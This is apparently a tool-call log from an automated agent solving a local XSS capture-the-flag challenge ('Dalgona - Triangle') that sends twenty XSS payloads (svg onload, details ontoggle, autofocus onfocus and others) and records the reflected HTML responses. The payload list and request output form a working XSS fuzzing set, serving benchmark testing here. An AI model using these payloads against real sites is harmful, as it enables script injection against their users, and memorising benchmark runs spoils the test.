# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3NQ5s3F8ZYyfSNNctsIw2nE04zu
- **Identifier**: f4_bruteforce_vectors

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
keyword: flag
max-body-size: 1200
max-requests: 20
method: GET
query:
    name: '{{params(p)}}'
redirect-times: 3
regexp: flag\{|Success|success
runtime_id: efd6d83b-cb47-4720-9689-c7840e530cb0
timeout: 10
url: http://127.0.0.1:33087/page
variables:
    p:
        - <svg onload=alert('XSS')>
        - <svg onload=alert(1)>
        - <svg onload=alert(document.domain)>
        - <svg onload=confirm('XSS')>
        - <svg onload=prompt('XSS')>
        - <svg onload=alert('XSS') >
        - <svg onload =alert('XSS')>
        - "<svg\tonload=alert('XSS')>"
        - <body onload=alert('XSS')>
        - <details open ontoggle=alert('XSS')>
        - <marquee onstart=alert('XSS')>
        - <video onloadstart=alert('XSS')>
        - <audio onloadstart=alert('XSS')>
        - <select autofocus onfocus=alert('XSS')>
        - <textarea autofocus onfocus=alert('XSS')>
        - <svg><animate onbegin=alert('XSS')>
        - <svg><set onbegin=alert('XSS')>
        - <x onmouseover=alert('XSS')>hover
        - <svg onload=eval(name)>
        - <svg onload=alert`XSS`>
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 941,
      "duration_ms": 268,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E HTTP/1.1\r\nHost: 127.0.0.1:33087\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 219,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sun, 13 Dec 2026 12:57:36 GMT\r\nContent-Length: 941\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss14.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    \u003csvg onload=alert('XSS')\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-2013348515.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sun, 13 Dec 2026 12:57:36 GMT\r\nContent-Length: 941\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss14.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    \u003csvg onload=alert('XSS')\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1096,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33087/page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E"
    },
    {
      "artifact_error": null,
      "body_size": 937,
      "duration_ms": 253,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%3Csvg+onload%3Dalert%281%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%3Csvg+onload%3Dalert%281%29%3E HTTP/1.1\r\nHost: 127.0.0.1:33087\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 211,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sun, 13 Dec 2026 12:57:36 GMT\r\nContent-Length: 937\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss14.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    \u003csvg onload=alert(1)\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-658737886.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sun, 13 Dec 2026 12:57:36 GMT\r\nContent-Length: 937\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss14.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    \u003csvg onload=alert(1)\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1092,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33087/page?name=%3Csvg+onload%3Dalert%281%29%3E"
    },
    {
      "artifact_error": null,
      "body_size": 951,
      "duration_ms": 274,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%3Csvg+onload%3Dalert%28document.domain%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%3Csvg+onload%3Dalert%28document.domain%29%3E HTTP/1.1\r\nHost: 127.0.0.1:33087\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 225,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sun, 13 Dec 2026 12:57:36 GMT\r\nContent-Length: 951\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss14.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    \u003csvg onload=alert(document.domain)\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-4286288140.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sun, 13 Dec 2026 12:57:36 GMT\r\nContent-Length: 951\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss14.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    \u003csvg onload=alert(document.domain)\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1106,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33087/page?name=%3Csvg+onload%3Dalert%28document.domain%29%3E"
    },
    {
      "artifact_error": null,
      "body_size": 943,
      "duration_ms": 263,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%3Csvg+onload%3Dconfirm%28%27XSS%27%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%3Csvg+onload%3Dconfirm%28%27XSS%27%29%3E HTTP/1.1\r\nHost: 127.0.0.1:33087\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 221,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sun, 13 Dec 2026 12:57:36 GMT\r\nContent-Length: 943\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss14.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    \u003csvg onload=confirm('XSS')\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-3002667900.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sun, 13 Dec 2026 12:57:36 GMT\r\nContent-Length: 943\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss14.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n    \n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\"\u003e\n                    \u003csvg onload=confirm('XSS')\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1098,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33087/page?name=%3Csvg+onload%3Dconfirm%28%27XSS%27%29%3E"
    },
    {
      "artifact_error": null,
      "body_size": 290,
      "duration_ms": 310,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%3Csvg+onload%3Dprompt%28%27XSS%27%29%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%3Csvg+onload%3Dprompt%28%27XSS%27%29%3E HTTP/1.1\r\nHost: 127.0.0.1:33087\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 220,
      "request_truncated": false,
      "response": "HTTP/1.0 500 INTERNAL SERVER ERROR\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sun, 13 Dec 2026 12:57:36 GMT\r\nContent-Length: 290\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 3.2 Final//EN\"\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-1986395008.txt",
      "response_preview": "HTTP/1.0 500 INTERNAL SERVER ERROR\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Sun, 13 Dec 2026 12:57:36 GMT\r\nContent-Length: 290\r\n\r\n\u003c!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 3.2 Final//EN\"\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 464,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:33087/page?name=%3Csvg+onload%3Dprompt%28%27XSS%27%29%3E"
    },
    {
      "artifact_error": null,
      "body_size": 942,
      "duration_ms": 214,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "flag",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29+%3E",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29+%3E HTTP/1.1\r\nHost: 127.0.0.1:33087\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 220,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.

... [truncated 31422 tokens, 122688 bytes and 1651 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

ow104/run_20261213-205044_pid1683375/temp/http-response-4231666643.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 13 Dec 2026 12:57:36 GMT
Content-Length: 952


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <details open ontoggle=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #11 ---
URL: http://127.0.0.1:33087/page?name=%3Cmarquee+onstart%3Dalert%28%27XSS%27%29%3E
Path: /page?name=%3Cmarquee+onstart%3Dalert%28%27XSS%27%29%3E
HTTPS: false
Status: 200
Size: 946 bytes
Duration: 232ms
request #11 packet (preview):
GET /page?name=%3Cmarquee+onstart%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:33087
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-2495031226.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 13 Dec 2026 12:57:37 GMT
Content-Length: 946


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <marquee onstart=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #12 ---
URL: http://127.0.0.1:33087/page?name=%3Cvideo+onloadstart%3Dalert%28%27XSS%27%29%3E
Path: /page?name=%3Cvideo+onloadstart%3Dalert%28%27XSS%27%29%3E
HTTPS: false
Status: 200
Size: 948 bytes
Duration: 219ms
request #12 packet (preview):
GET /page?name=%3Cvideo+onloadstart%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:33087
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-1712853504.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 13 Dec 2026 12:57:37 GMT
Content-Length: 948


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <video onloadstart=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #13 ---
URL: http://127.0.0.1:33087/page?name=%3Caudio+onloadstart%3Dalert%28%27XSS%27%29%3E
Path: /page?name=%3Caudio+onloadstart%3Dalert%28%27XSS%27%29%3E
HTTPS: false
Status: 200
Size: 926 bytes
Duration: 226ms
request #13 packet (preview):
GET /page?name=%3Caudio+onloadstart%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:33087
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-2321436145.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 13 Dec 2026 12:57:37 GMT
Content-Length: 926


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/new_triangle.png" alt="Start" width="150" height="150"><br>Let the game begin. Good Luck</div>
                    <input type=text name=name placeholder="Enter your name...">
                    
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #14 ---
URL: http://127.0.0.1:33087/page?name=%3Cselect+autofocus+onfocus%3Dalert%28%27XSS%27%29%3E
Path: /page?name=%3Cselect+autofocus+onfocus%3Dalert%28%27XSS%27%29%3E
HTTPS: false
Status: 200
Size: 955 bytes
Duration: 223ms
request #14 packet (preview):
GET /page?name=%3Cselect+autofocus+onfocus%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:33087
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-3082413737.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 13 Dec 2026 12:57:37 GMT
Content-Length: 955


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <select autofocus onfocus=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #15 ---
URL: http://127.0.0.1:33087/page?name=%3Ctextarea+autofocus+onfocus%3Dalert%28%27XSS%27%29%3E
Path: /page?name=%3Ctextarea+autofocus+onfocus%3Dalert%28%27XSS%27%29%3E
HTTPS: false
Status: 200
Size: 957 bytes
Duration: 214ms
request #15 packet (preview):
GET /page?name=%3Ctextarea+autofocus+onfocus%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:33087
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-4084795828.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 13 Dec 2026 12:57:37 GMT
Content-Length: 957


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <textarea autofocus onfocus=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #16 ---
URL: http://127.0.0.1:33087/page?name=%3Csvg%3E%3Canimate+onbegin%3Dalert%28%27XSS%27%29%3E
Path: /page?name=%3Csvg%3E%3Canimate+onbegin%3Dalert%28%27XSS%27%29%3E
HTTPS: false
Status: 200
Size: 921 bytes
Duration: 213ms
request #16 packet (preview):
